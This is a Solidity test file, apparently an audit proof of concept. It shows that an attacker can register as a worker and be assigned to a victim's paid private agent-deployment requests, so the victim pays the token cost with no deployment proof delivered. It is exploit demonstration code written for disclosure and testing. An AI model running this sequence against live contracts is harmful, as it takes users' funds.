// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_467_L08_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);
    uint256 internal constant COST = 100e18;
    bytes32 internal constant P1 = keccak256("project-one");
    bytes32 internal constant P2 = keccak256("project-two");

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _attackerRegistersWorker() private {
        vm.prank(ATTACKER);
        blueprint.setWorkerPublicKey(hex"1234");
    }

    function _victimUsesAttackerWorker() private {
        vm.startPrank(VICTIM);
        blueprint.createProjectIDAndPrivateDeploymentRequest(
            P1, "private-proposal-one", ATTACKER, "https://example.invalid"
        );
        blueprint.createAgentWithToken(
            P2, "private-proposal-two", ATTACKER, "https://example.invalid", address(mockToken)
        );
        vm.stopPrank();
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);
        _impact("cond_admin_action", 1);

        _setupPayment();

        uint256 victimBalanceBefore = mockToken.balanceOf(VICTIM);

        _attackerRegistersWorker();
        assertEq(blueprint.getWorkerPublicKey(ATTACKER).length, 2, "attacker worker key not registered");

        _victimUsesAttackerWorker();

        uint256 victimBalanceAfter = mockToken.balanceOf(VICTIM);
        assertEq(victimBalanceBefore - victimBalanceAfter, COST, "victim did not pay create-agent cost");

        bytes32 requestId = blueprint.getLatestDeploymentRequestID(VICTIM);
        (, address assignedWorker) = blueprint.requestDeploymentStatus(requestId);
        assertEq(assignedWorker, ATTACKER, "attacker was not assigned as private worker");
        assertEq(blueprint.getDeploymentProof(requestId).length, 0, "unexpected deployment proof");
    }
}
